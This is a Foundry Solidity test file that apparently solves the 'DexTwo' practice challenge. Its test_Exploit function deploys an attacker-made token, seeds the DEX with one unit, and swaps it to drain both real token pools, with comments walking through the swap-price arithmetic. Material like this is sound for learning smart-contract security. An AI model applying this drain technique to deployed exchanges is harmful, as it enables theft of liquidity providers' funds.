// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {DexTwo, SwappableTokenTwo} from "../src/DexTwo.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract DexTwoTest is Test {
    SwappableTokenTwo public swappabletoken1;
    SwappableTokenTwo public swappabletoken2;

    DexTwo public dexTwo;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dexTwo = new DexTwo();
        swappabletoken1 = new SwappableTokenTwo(
            address(dexTwo),
            "Swap",
            "SW",
            110
        );
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableTokenTwo(
            address(dexTwo),
            "Swap",
            "SW",
            110
        );
        vm.label(address(swappabletoken2), "Token 2");
        dexTwo.setTokens(address(swappabletoken1), address(swappabletoken2));

        dexTwo.approve(address(dexTwo), 100);
        dexTwo.add_liquidity(address(swappabletoken1), 100);
        dexTwo.add_liquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");
        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
        vm.startPrank(attacker);

        // 1) Deploy attacker-controlled token; since we're under prank(attacker),
        //    the initial supply is minted to the attacker.
        SwappableTokenTwo evilToken = new SwappableTokenTwo(
            address(dexTwo),
            "Evil",
            "EVL",
            1_000
        );

        // 2) Approve DexTwo to pull our Evil tokens for the swaps
        evilToken.approve(address(dexTwo), type(uint256).max);

        // --- Drain Token1 ---
        // 3) Seed the DEX with a tiny balance of EVL WITHOUT using onlyOwner function
        evilToken.transfer(address(dexTwo), 1); // DEX EVL balance = 1

        // 4) Swap EVL -> Token1 with amount = 1
        //    swapOut = amount * toBalance / fromBalance = 1 * 100 / 1 = 100
        //    => drains all Token1 in one go.
        dexTwo.swap(address(evilToken), address(swappabletoken1), 1);

        // --- Drain Token2 ---
        // After the first swap, DEX EVL balance increased by the 1 we sent in the swap:
        //   was 1 (seed) + 1 (taken from attacker in swap) = 2
        // DEX Token2 balance is still 100, so:
        //   swapOut = 2 * 100 / 2 = 100  => drains all Token2.
        dexTwo.swap(address(evilToken), address(swappabletoken2), 2);

        vm.stopPrank();

        is_Drained();
    }

    function is_Drained() internal view {
        require(swappabletoken1.balanceOf(address(dexTwo)) == 0);
        require(swappabletoken2.balanceOf(address(dexTwo)) == 0);
    }
}
